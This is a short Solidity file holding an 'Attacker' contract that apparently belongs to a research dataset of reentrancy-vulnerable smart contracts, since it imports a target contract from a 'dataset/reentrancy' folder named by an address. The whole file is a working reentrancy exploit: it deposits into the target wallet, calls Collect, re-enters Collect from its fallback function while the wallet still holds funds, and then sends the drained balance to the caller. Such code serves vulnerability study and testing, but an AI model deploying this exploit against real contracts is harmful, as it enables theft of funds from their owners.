pragma solidity ^0.4.24;
import "../dataset/reentrancy/0x7b368c4e805c3870b6c49a3f1f49f69af8662cf3.sol";

contract Attacker {
    W_WALLET public wallet;
    uint public amount;

    function Attacker(address _wallet) public {
        wallet = W_WALLET(_wallet);
    }

    function deposit() public payable {
        wallet.Put.value(msg.value)(0);
    }

    function attack(uint _am) public {
        amount = _am;
        wallet.Collect(_am);
    }

    function collectProfit() public {
        msg.sender.transfer(address(this).balance);
    }

    function() public payable {
        if (address(wallet).balance >= amount) {
            wallet.Collect(amount);
        }
    }
}
